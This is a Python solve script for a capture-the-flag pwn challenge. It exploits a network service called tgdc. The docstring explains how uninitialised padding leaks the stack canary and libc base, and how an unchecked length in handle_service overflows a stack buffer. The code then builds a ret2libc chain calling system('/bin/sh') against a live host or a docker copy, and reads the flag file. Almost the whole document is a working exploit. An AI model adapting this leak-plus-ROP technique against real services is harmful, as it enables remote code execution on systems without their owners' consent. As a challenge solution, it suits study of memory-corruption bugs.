#!/usr/bin/env python3
"""Random Bytes (pwn, 270) — uninitialised padding leak -> stack canary + libc base
-> overflow in handle_service -> ret2libc system("/bin/sh") -> read the vault file.

Why it works
------------
* send_encrypted() calls append_padding(dst, len), which does memcpy(dst, local, len)
  from an uninitialised 1032-byte stack buffer, so every encrypted reply leaks up to
  ~0x3cb bytes of this process's stack.  Locally stable offsets:
      pad[0x18:0x20] = stack canary           (low byte 00)
      pad[0x40:0x48] = libc + 0x19b4e0        (or pad[0x120] = libc + 0x19847e)
      pad[0xae] ..   = PIE (tgdc) pointers
* handle_service() copies the decrypted message body into a 4100-byte stack buffer
  with a length taken from the message header, and only checks that length against
  the *decrypted packet* size - not against the buffer.  So a long body smashes the
  canary (at buffer+0x1028) and the saved registers / return address (+0x1038..).

Usage
-----
    python3 solve.py            # live: ctf.schlisa.org 32534, then cat the vault
    python3 solve.py local      # docker --inetd reproduction
"""
import os
import re
import struct
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "files"))
from tgdc_client import C, Session, SockIO, i32, i64

HOST = "ctf.schlisa.org"
PORT = 32534

CANARY_OFF = 0x18
LIBC_LEAK_OFF = 0x40          # libc + 0x19b4e0
LIBC_LEAK_OFF2 = 0x120        # libc + 0x19847e (same base, cross-check)
LIBC_LEAK_REL = 0x19B4E0
LIBC_LEAK_REL2 = 0x19847E
LIBC_BIN_SH = 0x197031
LIBC_SYSTEM = 0x4C490
LIBC_POP_RDI = 0x277E5
LIBC_RET = 0x277E6

# stack frame of handle_service: buffer at rsp, canary at +0x1028, then the pushed
# r13/r12/rbp/rbx at +0x1038.. and the return address at +0x1058
BUF_TO_CANARY = 0x1008   # buffer is at rsp+0x20, canary at rsp+0x1028
RBX_OFF = 0x1018         # pushed rbx (passed to free); 0 -> free(NULL)
RET_OFF = 0x1038         # return address, rsp+0x1058


class PipeIO:
    """stdio of a `tgdc --inetd` child, for the local reproduction."""

    def __init__(self, proc):
        self.proc = proc
        self.rfd = proc.stdout.fileno()
        self.wfd = proc.stdin.fileno()

    def fileno(self):
        return self.rfd

    def recv(self):
        import select
        r, _, _ = select.select([self.rfd], [], [], 0.5)
        if not r:
            return b""
        try:
            d = os.read(self.rfd, 65536)
        except OSError:
            d = b""
        if not d:
            from tgdc_client import Closed
            raise Closed("child closed")
        return d

    def send(self, data):
        os.write(self.wfd, data)

    def close(self):
        self.proc.kill()


def leak(io, pings=15):
    s = Session(io, os.path.join(HERE, "files", "dc_public.pem")).handshake()
    best = b""
    for k in range(pings):
        s.send_encrypted(i32(C["ping"]) + i64(k))
        pad = s.recv_encrypted()["padding"]
        if len(pad) > len(best):
            best = pad
    return s, best


def exploit(s, pad):
    q = lambda off: struct.unpack_from("<Q", pad, off)[0]
    canary = q(CANARY_OFF)
    b1 = q(LIBC_LEAK_OFF) - LIBC_LEAK_REL
    b2 = q(LIBC_LEAK_OFF2) - LIBC_LEAK_REL2
    if b1 == b2:
        libc = b1
    elif b1 & 0xFFF == 0:
        libc = b1
    else:
        libc = b2
    assert canary & 0xFF == 0, hex(canary)
    assert libc & 0xFFF == 0, hex(libc)
    assert b1 == b2, (hex(b1), hex(b2))
    print("[*] canary = %#x" % canary)
    print("[*] libc   = %#x" % libc)

    chain = [
        libc + LIBC_POP_RDI, libc + LIBC_BIN_SH,
        libc + LIBC_RET, libc + LIBC_SYSTEM,
    ]
    body = bytearray(b"\x00" * (RET_OFF + 8 * len(chain)))
    struct.pack_into("<Q", body, BUF_TO_CANARY, canary)
    struct.pack_into("<Q", body, RBX_OFF, 0)             # rbx -> free(NULL)
    for i, q in enumerate(chain):
        struct.pack_into("<Q", body, RET_OFF + 8 * i, q)
    # first 4 bytes (the "constructor id") must not be ping
    body[0:4] = b"\x41\x41\x41\x41"
    s.send_encrypted(bytes(body))
    return s


def main():
    local = len(sys.argv) > 1 and sys.argv[1] == "local"
    if local:
        p = subprocess.Popen(
            ["docker", "run", "--rm", "-i", "--platform", "linux/amd64",
             "-v", os.path.join(HERE, "files") + ":/w:ro", "-e", "TGDC_KEY=/w/dc_key.pem", "-w", "/w",
             "fission-qa-clang18:noble", "/w/ld-linux-x86-64.so.2",
             "--library-path", "/w", "/w/tgdc", "--inetd"],
            stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
        io = PipeIO(p)
    else:
        io = SockIO(HOST, PORT)

    s, pad = leak(io)
    print("[*] leaked %d stack bytes" % len(pad))
    s = exploit(s, pad)

    # consume the rpc_error reply produced before the overflow returns
    time.sleep(0.5)
    try:
        s.recv_encrypted()
    except Exception:
        pass

    time.sleep(0.5)
    cmd = "cat /w/flag.txt\n" if local else "cat /opt/tg/flag.txt; cat flag.txt\n"
    io.send(cmd.encode())
    time.sleep(1.0)
    out = b""
    try:
        while True:
            d = io.recv()
            if not d:
                break
            out += d
            if b"}" in out:
                break
    except Exception:
        pass
    text = out.decode("latin1")
    print(text)
    m = re.search(r"LISATHON\{[^}]*\}", text)
    if m:
        print("FLAG:", m.group(0))


if __name__ == "__main__":
    main()
